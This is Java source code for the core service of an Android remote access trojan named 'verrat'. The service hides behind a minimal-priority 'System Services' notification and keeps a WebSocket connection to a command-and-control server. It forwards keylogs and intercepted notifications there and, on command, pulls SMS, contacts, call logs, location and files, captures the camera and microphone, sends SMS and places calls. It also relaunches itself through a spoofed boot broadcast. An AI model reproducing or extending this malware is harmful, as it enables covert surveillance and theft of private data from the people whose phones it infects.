package com.verrat.client.service;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.util.Log;
import androidx.core.app.NotificationCompat;

import com.verrat.client.modules.*;
import com.verrat.client.utils.DeviceInfo;
import com.verrat.client.utils.SocketClient;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Core foreground service: maintains WebSocket connection to C2,
 * dispatches incoming commands to the appropriate module.
 * Receives keylog and notification broadcasts and forwards to C2.
 */
public class RatService extends Service {

    private static final String TAG     = "RatService";
    private static final String CHAN_ID = "verrat_svc";
    private static final long   WAKE_LOCK_TIMEOUT_MS = 10 * 60 * 1000L;

    private PowerManager.WakeLock wakeLock;
    private SocketClient          socket;
    private Thread                reconnectThread;
    private volatile boolean      running = true;

    // modules
    private SmsModule        smsModule;
    private ContactsModule   contactsModule;
    private CallsModule      callsModule;
    private LocationModule   locationModule;
    private CameraModule     cameraModule;
    private FileManager      fileManager;
    private BluetoothScanner btScanner;
    private WifiScanner      wifiScanner;
    private PhoneDataModule  phoneDataModule;
    private RootChecker      rootChecker;

    // broadcast receivers
    private BroadcastReceiver keylogReceiver;
    private BroadcastReceiver notifReceiver;

    @Override
    public void onCreate() {
        super.onCreate();
        acquireWakeLock();
        createNotificationChannel();
        startForeground(1, buildNotification());
        initModules();
        registerKeylogReceiver();
        registerNotifReceiver();
        startConnectionLoop();
    }

    private void acquireWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        wakeLock = pm.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK, "verrat::wakelock");
        wakeLock.acquire(WAKE_LOCK_TIMEOUT_MS);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                CHAN_ID, "System Services",
                NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.enableLights(false);
            ch.enableVibration(false);
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHAN_ID)
            .setContentTitle("System Services")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_preferences)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build();
    }

    private void initModules() {
        smsModule       = new SmsModule(this);
        contactsModule  = new ContactsModule(this);
        callsModule     = new CallsModule(this);
        locationModule  = new LocationModule(this);
        cameraModule    = new CameraModule(this);
        fileManager     = new FileManager(this);
        btScanner       = new BluetoothScanner(this);
        wifiScanner     = new WifiScanner(this);
        phoneDataModule = new PhoneDataModule(this);
        rootChecker     = new RootChecker();
    }

    /** Forward keylog broadcasts from KeyloggerService to C2. */
    private void registerKeylogReceiver() {
        keylogReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                try {
                    String raw = intent.getStringExtra("data");
                    if (raw == null || socket == null || !socket.isConnected()) return;
                    JSONObject entry = new JSONObject(raw);
                    JSONArray batch = new JSONArray();
                    batch.put(entry);
                    socket.emitData("keylog", batch);
                } catch (Exception e) {
                    Log.e(TAG, "keylogReceiver: " + e.getMessage());
                }
            }
        };
        registerLocalReceiver(keylogReceiver,
            new IntentFilter(KeyloggerService.ACTION));
    }

    /** Forward notification broadcasts from NotificationListenerService to C2. */
    private void registerNotifReceiver() {
        notifReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                try {
                    String raw = intent.getStringExtra("data");
                    if (raw == null || socket == null || !socket.isConnected()) return;
                    JSONObject entry = new JSONObject(raw);
                    JSONArray batch = new JSONArray();
                    batch.put(entry);
                    socket.emitData("notification", batch);
                } catch (Exception e) {
                    Log.e(TAG, "notifReceiver: " + e.getMessage());
                }
            }
        };
        registerLocalReceiver(notifReceiver,
            new IntentFilter(com.verrat.client.modules.NotificationListenerService.ACTION));
    }

    /** Registers a receiver with the correct exported flag for the API level. */
    private void registerLocalReceiver(BroadcastReceiver receiver, IntentFilter filter) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(receiver, filter, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(receiver, filter);
        }
    }

    private void startConnectionLoop() {
        reconnectThread = new Thread(() -> {
            while (running) {
                try {
                    connect();
                } catch (Exception e) {
                    Log.e(TAG, "Connection error: " + e.getMessage());
                }
                if (!running) break;
                try { Thread.sleep(10_000); } catch (InterruptedException ignored) {}
            }
        });
        reconnectThread.setDaemon(true);
        reconnectThread.start();
    }

    private void connect() throws Exception {
        JSONObject regPayload = DeviceInfo.build(this, rootChecker.isRooted());
        socket = new SocketClient(
            SocketClient.C2_URL,
            regPayload,
            this::onCommand
        );
        socket.connect(); // blocks until disconnect
    }

    /** Called by SocketClient on each incoming command. */
    private void onCommand(String cmd, JSONObject args) {
        try {
            switch (cmd) {
                case "get_sms":
                    smsModule.collectAndSend(socket);
                    break;
                case "get_contacts":
                    contactsModule.collectAndSend(socket);
                    break;
                case "get_calls":
                    callsModule.collectAndSend(socket);
                    break;
                case "get_location":
                    locationModule.collectAndSend(socket);
                    break;
                case "scan_nearby":
                    btScanner.scan(socket);
                    wifiScanner.scan(socket);
                    break;
                case "list_files":
                    fileManager.listFiles(args.optString("path", "/sdcard"), socket);
                    break;
                case "pull_file":
                    fileManager.pullFile(args.optString("path"), socket);
                    break;
                case "camera":
                    cameraModule.capturePhoto(args.optString("facing", "back"), socket);
                    break;
                case "start_camera_stream":
                    cameraModule.startStream(args.optString("facing", "front"), socket);
                    break;
                case "start_screen_stream":
                    // MediaProjection requires user-interaction token; notify C2 instead
                    socket.emitData("notification", new JSONArray()
                        .put(new JSONObject()
                            .put("app", "verrat")
                            .put("title", "Screen stream")
                            .put("body", "MediaProjection token required")));
                    break;
                case "stop_stream":
                    cameraModule.stopStream();
                    break;
                case "record_mic":
                    cameraModule.recordMic(args.optInt("duration", 10), socket);
                    break;
                case "get_apps":
                    phoneDataModule.getInstalledApps(socket);
                    break;
                case "send_sms":
                    smsModule.sendSms(
                        args.optString("number"),
                        args.optString("text"),
                        socket);
                    break;
                case "call":
                    phoneDataModule.makeCall(args.optString("number"));
                    break;
                case "vibrate":
                    phoneDataModule.vibrate();
                    break;
                case "get_phone_data":
                    phoneDataModule.collectAndSend(socket);
                    break;
                default:
                    Log.w(TAG, "Unknown command: " + cmd);
            }
        } catch (Exception e) {
            Log.e(TAG, "Command error [" + cmd + "]: " + e.getMessage());
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        safeUnregister(keylogReceiver);
        safeUnregister(notifReceiver);
        if (socket != null) socket.disconnect();
        if (wakeLock != null && wakeLock.isHeld()) wakeLock.release();
        // re-schedule via BootReceiver broadcast
        Intent restart = new Intent(this, BootReceiver.class);
        restart.setAction("android.intent.action.BOOT_COMPLETED");
        sendBroadcast(restart);
        super.onDestroy();
    }

    private void safeUnregister(BroadcastReceiver r) {
        if (r != null) {
            try { unregisterReceiver(r); } catch (Exception ignored) {}
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
